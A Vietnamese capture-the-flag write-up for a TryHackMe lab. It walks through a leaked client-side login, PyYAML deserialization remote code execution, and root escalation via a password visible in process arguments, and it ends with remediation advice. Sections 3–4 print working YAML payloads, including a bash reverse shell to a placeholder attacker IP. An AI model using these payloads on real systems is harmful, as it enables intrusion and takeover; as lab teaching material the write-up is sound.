# 🏖️ Beach Day — TryHackMe Write-up

> **Chủ đề:** Client-Side Credential Leak · PyYAML Deserialization RCE · Privilege Escalation (process args)
> **Độ khó:** Medium
> **Nền tảng:** [TryHackMe](https://tryhackme.com/)
> **Tác giả write-up:** wduwdu
> **Ngày:** 18/12/2026

---

## 📌 Tóm tắt (TL;DR)

App **Beach Bar** (Python + Gunicorn) có:

1. **Credential lộ trong source client-side** → đăng nhập (`dj:dJ`).
2. Chức năng **import file `.yml`** nhận dữ liệu do user kiểm soát → **PyYAML deserialization RCE** (`!!python/object/apply:os.system`).
3. Reverse shell với quyền user `bartender` → **flag 1 (user)**.
4. **Privesc:** `ps aux` lộ mật khẩu root ngay trong **tham số tiến trình** `jukeboxd.py --stream-pass SunsetSpritz2024!` → `su root` → **flag 2 (root)**.

---

## 🗺️ Mục lục

1. [Reconnaissance](#1--reconnaissance)
2. [Credential lộ ở client-side](#2--credential-lộ-ở-client-side)
3. [PyYAML Deserialization RCE](#3--pyyaml-deserialization-rce)
4. [Reverse shell & User flag](#4--reverse-shell--user-flag)
5. [Privilege Escalation → Root flag](#5--privilege-escalation--root-flag)
6. [Bài học & Cách phòng chống](#6--bài-học--cách-phòng-chống)

---

## 1. 🔍 Reconnaissance

`nmap -sV` cho thấy một web app Python:

![Nmap scan](images/beachday-01-nmap.png)

```text
PORT   STATE SERVICE VERSION
80/tcp open  http    Gunicorn
|  http-title: Beach Bar // Sign in
|_Requested resource was /login
|_http-server-header: gunicorn
```

→ Web viết bằng **Python**, chạy trên **Gunicorn**, bắt đăng nhập ở `/login`. `dirsearch` khi chưa login **không có gì** để tương tác.

**Target:** `http://10.49.184.29`

---

## 2. 🔑 Credential lộ ở client-side

Đọc kỹ **source phía client** (View Source / JS) của trang login, thấy **credential bị leak**:

```text
dj : dJ
```

Đăng nhập thành công. Bên trong có 2 field thú vị: **export** và **import**, làm việc với file **`.yml`** — và **dữ liệu import hoàn toàn do user kiểm soát**.

---

## 3. 🧨 PyYAML Deserialization RCE

Tìm `.yml RCE` → đúng là một lỗ hổng thật: **YAML deserialization** trong **PyYAML**. Quá trình khởi tạo object của PyYAML (`FullLoader`) không chặn triệt để các constructor nguy hiểm → attacker có thể gọi **hàm hệ thống** như `os.system()`.

![PyYAML FullLoader RCE](images/beachday-02-pyyaml-cve.png)

Trường hợp này rơi đúng vào kịch bản *"APIs parsing YAML request bodies"* — app parse file YAML do user upload. Vì web dùng Python, ta dùng payload YAML kiểu Python:

```yaml
!!python/object/apply:os.system ["id"]
```

Import file này — server trả về **`0`** (exit code của `os.system`) → **payload chạy thành công**, xác nhận RCE.

---

## 4. 🐚 Reverse shell & User flag

Đổi command sang reverse shell. Trên máy attack mở listener (`nc -lvnp <PORT>`), rồi gửi payload:

```yaml
!!python/object/apply:os.system ["bash -c 'bash -i >& /dev/tcp/<ATTACKER_IP>/<PORT> 0>&1'"]
```

Nhận được shell, kiểm tra quyền:

```bash
id
# uid=1001(bartender) gid=1001(bartender) groups=1001(bartender)
```

Đọc flag user:

```bash
cat ~/user.txt
# THM{****************}   (flag 1 - user)
```

---

## 5. ⬆️ Privilege Escalation → Root flag

Đề gợi ý có gì đó liên quan tới **`jukeboxd`**. Soi các tiến trình đang chạy:

```bash
ps -aux | grep jukeboxd
```

```text
root  613  ... /opt/beach-bar/venv/bin/python /opt/beach-bar/jukeboxd/jukeboxd.py --stream-pass SunsetSpritz2024! --bitrate 320k
```

→ **Mật khẩu bị nhét thẳng vào tham số dòng lệnh** của một tiến trình chạy bằng `root`: `--stream-pass SunsetSpritz2024!`. Mọi user đều đọc được qua `ps`.

Thử `su` sang root bằng mật khẩu này:

```bash
su root
# Password: SunsetSpritz2024!
id
# uid=0(root) gid=0(root) groups=0(root)
```

Ổn định shell rồi đọc flag root:

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
cat ~/root.txt
# THM{****************}   (flag 2 - root)
```

> 🎉 Hoàn thành: credential lộ client-side → PyYAML RCE (user `bartender`) → mật khẩu root lộ trong process args → root.

---

## 6. 🛡️ Bài học & Cách phòng chống

### Về kỹ thuật khai thác
- **Luôn đọc source client-side** — credential, comment, endpoint ẩn hay bị bỏ quên ở đó.
- Chức năng **import/parse YAML** do user kiểm soát ⇒ nghi **deserialization RCE**. Payload Python: `!!python/object/apply:os.system [...]`, `!!python/object/new`, `subprocess.*`.
- Enum privesc: **`ps aux`** rất hay lộ secret truyền qua **tham số dòng lệnh** (DB pass, stream-pass, API key). Cũng xem `/proc/<pid>/cmdline`, biến môi trường, cron, SUID.
- Reverse shell xong nhớ **stabilize**: `python3 -c 'import pty;pty.spawn("/bin/bash")'`.

### Về phía phòng thủ (Remediation)
- **Không hard-code credential** trong HTML/JS gửi về client.
- Parse YAML bằng **`yaml.safe_load()`** (chỉ tạo type cơ bản), không dùng `load`/`full_load` trên dữ liệu không tin cậy.
- **Không truyền secret qua tham số dòng lệnh** (hiện trong `ps`/`/proc`); dùng biến môi trường có kiểm soát, file quyền hạn chặt, hoặc secret manager.
- Chạy service với quyền tối thiểu; không để tiến trình `root` nhận secret dạng plaintext ai cũng đọc được.

---

<div align="center">

**— Hết write-up —**

*Made with ☕ by wduwdu*

</div>
